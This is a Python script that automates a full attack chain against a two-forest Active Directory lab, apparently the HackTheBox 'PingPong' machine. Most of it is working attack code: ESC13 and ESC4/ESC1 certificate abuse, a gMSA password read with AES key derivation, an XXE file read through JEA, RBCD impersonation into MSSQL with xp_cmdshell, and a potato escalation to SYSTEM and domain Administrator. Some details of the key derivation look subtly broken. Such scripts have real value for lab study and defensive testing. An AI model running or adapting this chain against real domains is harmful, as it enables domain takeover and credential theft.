#!/usr/bin/env python3
"""PingPong, end to end reproduction.

Scope: authorized HTB lab instance only. Targets, the starting credential and any
reset password are supplied at run time (environment or argument). No credential,
hash or flag is embedded in this file.

Phases
  1  ESC13: passwordless TGT from the TemporaryWinRM template
  2  Seat a foreign principal: group scope change plus FSP membership
  3  gMSA: read msDS-ManagedPassword and derive the AES256 key
  4  JEA: XML external entity file read as the service account
  5  RBCD into MSSQL, then SeImpersonate to SYSTEM
  6  ESC4 template rewrite, ESC1 request, PKINIT to Administrator

Requirements: certipy, bloodyAD, impacket, pypsrp, ldap3. Phases 5 and 6 assume
the second controller is routable; on an engagement where it is not, relay the
needed ports through the first controller first (SMB 445, LDAP 389, KDC 88,
WinRM 5985, MSSQL 1433).
"""

import argparse
import hashlib
import os
import subprocess
import sys
from getpass import getpass

PING_REALM = "ping.htb"
PONG_REALM = "pong.htb"
PING_DC = "dc1.ping.htb"
PONG_DC = "dc2.pong.htb"

PING_SID = "S-1-5-21-750635624-2058721901-1932338391"
PONG_SID = "S-1-5-21-2410575906-3092493790-2123333151"
ADMIN_RID = "500"

GMSA_DN = "CN=Pong_gMSA$,CN=Managed Service Accounts,DC=pong,DC=htb"
GMSA_MANAGERS = "CN=gMSA Managers,OU=Groups,DC=pong,DC=htb"
SVC_SQL = "CN=svc_sql,OU=Service Accounts,DC=pong,DC=htb"
TEMPLATE_DN = ("CN=SmartcardAuthentication,CN=Certificate Templates,"
               "CN=Public Key Services,CN=Services,CN=Configuration,DC=ping,DC=htb")
ROBERTS_DN = "CN=c.roberts,CN=Users,DC=ping,DC=htb"


def run(cmd, env=None, check=True):
    """Echo and run a command, returning its output."""
    print("$ " + " ".join(cmd))
    p = subprocess.run(cmd, text=True, capture_output=True,
                       env={**os.environ, **(env or {})})
    out = (p.stdout or "") + (p.stderr or "")
    if out.strip():
        print(out.strip())
    if check and p.returncode != 0:
        raise SystemExit(f"command failed ({p.returncode}): {cmd[0]}")
    return out


def phase1_esc13(args):
    """ESC13: enroll on the template whose issuance policy carries a group link."""
    run(["certipy", "req", "-k", "-no-pass", "-target", PING_DC, "-dc-ip", args.dc_ip,
         "-template", "TemporaryWinRM", "-ca", "ping-DC1-CA", "-pfx", "c.roberts.pfx"])
    run(["certipy", "auth", "-pfx", "c.roberts.pfx", "-dc-ip", args.dc_ip,
         "-domain", PING_REALM, "-username", "c.roberts"])


def phase2_seat_foreign(args):
    """Cross-forest seating: Global blocks foreign principals, Domain Local allows them."""
    from impacket.ldap import ldap as ldap3
    from impacket.ldap import ldaptypes
    from impacket.krb5.ccache import CCache

    ccache, user, domain = CCache.loadFile(args.ccache), args.user, PONG_REALM
    cred = ccache.credentials[0].header
    principal = "/".join(c.fields["data"].decode() for c in cred["client"].components)

    conn = ldap3.LDAPConnection(f"ldap://{PONG_DC}", baseDN=f"DC=pong,DC=htb")
    conn.kerberosLogin(user, "", PONG_REALM, args.dc_ip, lmhash="", nthash="",
                       useCache=True)

    # 1. the group must become Domain Local before it can hold a foreign SID
    conn.modify(GMSA_MANAGERS, {"groupType": [(2, ["-2147483644"])]})
    print("[+] gMSA Managers is now Domain Local")

    # 2. add the ping user; the write creates the FSP
    conn.modify(GMSA_MANAGERS, {"member": [(0, [ROBERTS_DN])]})
    print("[+] foreign principal seated")

    conn.search(searchFilter="(objectClass=group)", attributes=["member"])
    for entry in conn.searchResult:
        members = [m for m in entry["attributes"] if m["type"] == "member"]
        print("    members:", [str(m["vals"]) for m in members])


def phase3_gmsa_key(args):
    """Read the managed password blob and derive the AES256 key (RFC 3962 style)."""
    from impacket.ldap import ldap as ldap3

    conn = ldap3.LDAPConnection(f"ldap://{PONG_DC}", baseDN=f"DC=pong,DC=htb")
    conn.kerberosLogin(args.user, "", PONG_REALM, args.dc_ip, useCache=True)

    for attempt in range(1, 6):
        conn.search(searchFilter="(sAMAccountName=Pong_gMSA$)",
                    attributes=["msDS-ManagedPassword", "dNSHostName"])
        entry = conn.searchResult[0]["attributes"]
        blob = next(a["vals"][0] for a in entry if a["type"] == "msDS-ManagedPassword")
        if isinstance(blob, str):
            blob = blob.encode("latin-1")

        # MS-ADTS: current password offset and length live at bytes 24 and 26
        cur_off = int.from_bytes(blob[24:26], "little")
        cur_len = int.from_bytes(blob[26:28], "little")
        raw = blob[cur_off:cur_off + cur_len]

        # the stored bytes are UTF-16LE; the key is derived from their UTF-8 form
        material = raw.decode("utf-16-le", "replace").encode("utf-8")
        salt = (PONG_REALM.upper() + "host" + "pong_gmsa.pong.htb").encode()
        key = hashlib.pbkdf2_hmac("sha1", material, salt, 4096, 32)

        with open("k_AES256.txt", "w") as fh:
            fh.write(key.hex())
        print(f"[+] attempt {attempt}: AES256 key derived")
        break

    # the blob rotates, so derive and use it in the same action
    run(["getTGT.py", "-aesKey", open("k_AES256.txt").read().strip(),
         f"{PONG_REALM}/Pong_gMSA$", "-dc-ip", PONG_DC])


def phase4_jea_xxe(args):
    """JEA endpoint as the gMSA: external entity reads a file in ConstrainedLanguage."""
    from pypsrp.powershell import PowerShell, RunspacePool
    from pypsrp.wsman import WSMan

    target = args.history_path
    script = (
        "$xml = @'\n<?xml version=\"1.0\"?>\n"
        f"<!DOCTYPE root [<!ENTITY x SYSTEM \"file:///{target}\">]>\n"
        "<root>&x;</root>\n'@\n"
        "$x = [System.Xml.XmlDocument]::new(); $x.LoadXml($xml); "
        "$x.DocumentElement.InnerText"
    )

    wsman = WSMan(PING_DC, auth="kerberos", ssl=False, port=5985,
                  negotiate_service="HTTP", cert_validation=False)
    with RunspacePool(wsman, configuration_name="restricted") as pool:
        ps = PowerShell(pool)
        ps.add_script(script)
        ps.invoke()
        for line in ps.output:
            print(str(line))


def phase5_rbcd_sql(args):
    """Writable RBCD on a service account, then SeImpersonate on its SQL context."""
    run(["bloodyAD", "--host", PONG_DC, "-d", PONG_REALM, "-u", args.user, "-k",
         "add", "rbcd", SVC_SQL, "Pong_gMSA$"])
    run(["getST.py", "-spn", "mssqlsvc/" + PONG_DC, "-impersonate", args.sql_user,
         "-dc-ip", PONG_DC, "-k", "-no-pass", f"{PONG_REALM}/Pong_gMSA$"])

    sql = (
        "EXEC sp_configure 'show advanced options',1; RECONFIGURE;\n"
        "EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;\n"
        "xp_cmdshell \"C:\\ProgramData\\gp.exe -cmd C:\\ProgramData\\add-admin.cmd\"\n"
    )
    print("[*] run in mssqlclient as the impersonated login:\n" + sql)
    print("[*] GodPotato takes ONE command line token; a split argument list "
          "opens an empty cmd.exe and runs nothing")


def phase6_esc4_esc1(args):
    """ESC4 rewrite, ESC1 request with the Administrator SID, then PKINIT."""
    run(["bloodyAD", "--host", PING_DC, "-d", PING_REALM, "-u", args.ca_manager, "-k",
         "set", "object", TEMPLATE_DN, "msPKI-Certificate-Name-Flag", "-v", "1"])
    run(["bloodyAD", "--host", PING_DC, "-d", PING_REALM, "-u", args.ca_manager, "-k",
         "add", "genericAll", TEMPLATE_DN, f"{PING_SID}-2617"])
    run(["certipy", "req", "-k", "-no-pass", "-target", PING_DC, "-dc-ip", args.dc_ip,
         "-ca", "ping-DC1-CA", "-template", "SmartcardAuthentication",
         "-upn", f"Administrator@{PING_REALM}", "-sid", f"{PING_SID}-{ADMIN_RID}",
         "-pfx", "administrator.pfx"])
    run(["certipy", "auth", "-pfx", "administrator.pfx", "-username", "Administrator",
         "-domain", PING_REALM, "-dc-ip", args.dc_ip])


PHASES = {
    "1": ("ESC13 foothold", phase1_esc13),
    "2": ("Cross-forest seating", phase2_seat_foreign),
    "3": ("gMSA key", phase3_gmsa_key),
    "4": ("JEA entity read", phase4_jea_xxe),
    "5": ("RBCD to SYSTEM", phase5_rbcd_sql),
    "6": ("ESC4 to ESC1", phase6_esc4_esc1),
}


def main():
    ap = argparse.ArgumentParser(description="PingPong reproduction (authorized lab only)")
    ap.add_argument("phase", choices=list(PHASES) + ["all"], help="phase to run")
    ap.add_argument("--dc-ip", required=True, help="address of dc1.ping.htb")
    ap.add_argument("--ccache", default="c.roberts.ccache", help="Kerberos cache to use")
    ap.add_argument("--user", default="c.roberts", help="principal for LDAP and RBCD writes")
    ap.add_argument("--sql-user", default="c.adam", help="SQL login to impersonate")
    ap.add_argument("--ca-manager", default="R.Martinelli",
                    help="pong principal seated in ping CA Managers")
    ap.add_argument("--history-path", default=(
        "C:/Users/Pong_gMSA$/AppData/Roaming/Microsoft/Windows/PowerShell/"
        "PSReadLine/ConsoleHost_history.txt"), help="file to read through JEA")
    args = ap.parse_args()

    todo = list(PHASES) if args.phase == "all" else [args.phase]
    for key in todo:
        label, fn = PHASES[key]
        print(f"\n=== phase {key}: {label} ===")
        fn(args)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        sys.exit(130)